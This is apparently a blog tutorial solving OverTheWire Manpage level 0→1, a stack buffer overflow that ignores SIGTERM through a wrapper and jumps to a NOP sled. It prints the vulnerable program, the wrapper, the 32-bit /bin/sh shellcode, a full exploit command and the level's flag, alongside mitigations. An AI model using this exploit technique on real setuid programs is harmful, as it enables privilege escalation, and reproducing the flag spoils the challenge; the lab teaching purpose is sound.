---
title: "OverTheWire Manpage — Level 0 → 1"
description: "A step by step tutorial for OverTheWire Manpage Level 0 → 1."
pubDate: "2025-05-21"
slug: "overTheWire-Manpage-Level-0-to-1"
category: "Pwn"
series: "manpage"
seriesOrder: 1
difficulty: "Advanced"
tags: ["overthewire", "pwn", "linux", "buffer-overflow", "gdb", "ssh", "shellcode"]
officialUrl: "https://overthewire.org/wargames/manpage/manpage1.html"
comments: true
readingTime: 5
---

## Login

Use the **manpage0** account from the previous level.

```bash
ssh manpage0@manpage.labs.overthewire.org -p 2224
# password: manpage0
```

---

## Goal

Overflow the buffer to gain control of EIP and execute shellcode, **but** the challenge raises `SIGTERM` on long input. We must **ignore** `SIGTERM` so the program doesn't terminate before our payload runs.

## Given program

```c
#include <stdio.h>
#include <string.h>
#include <signal.h>

int main(int argc, char *argv[])
{
    char buf[256];
    if(!argv[1]) return 0;
    strcpy(buf, argv[1]);
    if(strlen(buf) >= sizeof(buf) - 1) // no obos :)
        raise(SIGTERM);
    return 0;
}
```

The input is copied into a fixed 256-byte stack buffer using `strcpy` (unsafe), then the program calls `raise(SIGTERM)` if the length is long. We'll make the target **ignore** `SIGTERM` so execution continues into our shellcode.

## Under the hood: signals across `execve()` and stack flow

Two Linux kernel behaviors make this bypass clean and reliable:

1. **Why `SIG_IGN` survives `execve()`:** Each process has a signal disposition table telling the kernel what to do when a signal arrives (`SIG_DFL` default action, `SIG_IGN` ignore, or a pointer to a custom handler function). During `execve()`, the kernel wipes the old address space and maps a brand-new binary image. Any custom handler pointer from the old process is meaningless in the new address space, so the kernel resets caught signals to `SIG_DFL`. Signals set to **`SIG_IGN`**, however, hold no user-space pointer and **remain ignored across `execve()`** (POSIX guarantees this, except for `SIGCHLD` in certain edge cases). When `manpage1` calls `raise(SIGTERM)`, the kernel checks its disposition table, sees `SIG_IGN`, and silently drops the signal.
2. **Why `// no obos :)` fails after `strcpy`:** The source author added `if (strlen(buf) >= sizeof(buf) - 1)` to guard against an off-by-one or buffer overflow, *after* `strcpy(buf, argv[1])` had already written past `buf`. Because `buf` and the saved `EIP` are already overwritten before `raise(SIGTERM)` executes, ignoring `SIGTERM` lets `main` continue normally to `return 0;` and pop our forged return address:

```text
[wrapper: pwn]
  |-- signal(SIGTERM, SIG_IGN)
  |-- execve("/manpage/manpage1", arg, envp={NULL})
         |
         v
[target: manpage1]  (inherits SIGTERM = SIG_IGN, empty envp!)
  |-- strcpy(buf, argv[1])  --> overwrites buf[256] + EBP(4) + EIP(4)
  |-- raise(SIGTERM)        --> ignored by kernel!
  |-- main returns (ret)    --> pops forged EIP -> NOP sled -> /bin/sh
```

Passing `char* envp[] = { NULL };` in `pwn.c` does more than keep the wrapper tidy: environment strings live near the top of the user stack above `argv`, so an empty `envp` removes shell-specific variables (`PS1`, `LS_COLORS`, `SSH_TTY`) and keeps `&buf` highly consistent between runs.

## Approach

1. Launch the target via a **wrapper** that sets `signal(SIGTERM, SIG_IGN)` before `execve()`. Signals set to `SIG_IGN` stay ignored across `exec`.
2. Craft a payload: `NOP sled` + `/bin/sh` shellcode + padding + **RET → sled**.
3. Use `gdb` to confirm the **offset (260)** and choose a reliable return address inside the sled.

## Wrapper (disable SIGTERM, then execve target)

```c
// pwn.c
#include <unistd.h>
#include <signal.h>
#include <string.h>

int main(int argc, char* argv[]){
    char* arg[]={
        "/manpage/manpage1",
        argc > 1 ? argv[1] : NULL,
        NULL
    };
    char* envp[]={ NULL };
    signal(SIGTERM, SIG_IGN);   // keep ignored across exec
    execve("/manpage/manpage1", arg, envp);
    return 0; // if execve fails
}
```

Compile (writeable dirs like `/tmp` are safest):

```bash
cc -m32 -fno-stack-protector -z execstack -o pwn pwn.c
```

> Notes: `-m32` if toolchain supports 32-bit; stack protections disabled for lab reproducibility. If not available, omit and proceed—OTW binaries are usually compiled without protections suitable for the exercise.

## Finding the offset & buffer address

```bash
gdb -q /manpage/manpage1 <<'GDB'
set disassembly-flavor intel
break *main
run AAAA
print/x &buf
quit
GDB
```

* Offset to EIP is **260** bytes.
* Use `&buf` you just printed and choose `RET = &buf + 120` (lands in the middle of the 100-byte sled + shellcode). Adjust ±16 if needed.

## Payload layout

* `\x90` × 100  (NOP sled)
* `/bin/sh` shellcode (classic 32-bit Linux):
  `\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80\x31\xc0\x40\xcd\x80`
* `A` × 132 (padding up to EIP at offset 260)
* little-endian RET to sled (e.g., `\x48\xdc\xff\xff` for `0xffffdc48`) — **adjust** for your run.

## Exploit

```bash
./pwn $(python3 -c 'import sys,struct;
payload  = b"\x90"*100
payload += b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"
payload += b"\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80\x31\xc0\x40\xcd\x80"
payload += b"A"*132
payload += struct.pack("<I", 0xffffdc48)  # example: &buf+120; replace with your value
sys.stdout.buffer.write(payload)')
```

This yields a shell and the flag `febiukovie`.

### Why this works

* `signal(SIGTERM, SIG_IGN)` remains in effect across `execve`, so the target ignores `raise(SIGTERM)` and continues running.
* With `strcpy` into a 256-byte buffer and total input >260 bytes, we overwrite **EIP**.
* Jumping into the NOP sled transfers control to our `/bin/sh` shellcode.

## Companion inspection & debugging notes

Before relying solely on trial-and-error in `gdb`, you can verify the binary's protections and exact frame offset with `checksec` or `objdump`:

```bash
objdump -M intel -d /manpage/manpage1
readelf -l /manpage/manpage1 | grep -A1 GNU_STACK
```

* In `objdump`, inspect `main`'s stack allocation and the `lea eax, [ebp - ...]` instruction passed to `strcpy`. Seeing `buf` placed at `ebp - 0x100` (256 bytes below saved `EBP`) explains why `256 + 4 = 260` bytes reach the saved `EIP`—matching `100 (NOPs) + 28 (shellcode) + 132 ('A') = 260` in our payload.
* **Aligning `gdb` with `./pwn`:** Remember that `gdb` injects extra environment variables (`LINES`, `COLUMNS`) and runs `/manpage/manpage1` directly rather than via `envp = { NULL }`. Inside `gdb`, you can run `unset environment` (or compare with `env -i` outside `gdb`) so `&buf` closely mirrors what `./pwn` sees at runtime. Also note that `gdb` drops SUID privileges when debugging `/manpage/manpage1`, so confirm `id` only when executing `./pwn` outside the debugger.

## Defensive takeaway: why post-copy checks fail

Validating buffer length *after* calling `strcpy` is a classic anti-pattern: once memory past `buf` is corrupted, control flow and local variables can no longer be trusted, and relying on `raise(SIGTERM)` delegates termination to a signal disposition inherited from an untrusted parent process.

* **Check before copying:** Enforce bounds up front (`if (strlen(argv[1]) >= sizeof(buf)) _exit(1);`) or use `snprintf(buf, sizeof(buf), "%s", argv[1])` with truncation checks.
* **Use un-ignorable termination:** If a security invariant fails, call `_exit(1)` or `abort()` (which actively unblocks and resets `SIGABRT` to `SIG_DFL` before raising it) rather than `raise(SIGTERM)`.
* **Compiler & OS mitigations:** Enabling **Stack Canaries** (`-fstack-protector-strong`), **NX** (non-executable stack), and **ASLR + PIE** stops both the unchecked return overwrite and stack shellcode execution even if a length bug slips into production.

## Troubleshooting

* `Segmentation fault` immediately: your RET likely misses the sled. Adjust by ±16–32 bytes relative to `&buf+120`.
* `illegal option -m32` / cannot find 32-bit libs: drop `-m32`; exploit layout remains the same on this box.
* `python: command not found`: use `python3`.

---

**Congrats 🎉** You’re now through **Level 0 → 1** — time to RTFM even harder for Level **1 → 2**!

---

## Thanks for reading!

See you in the next level — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
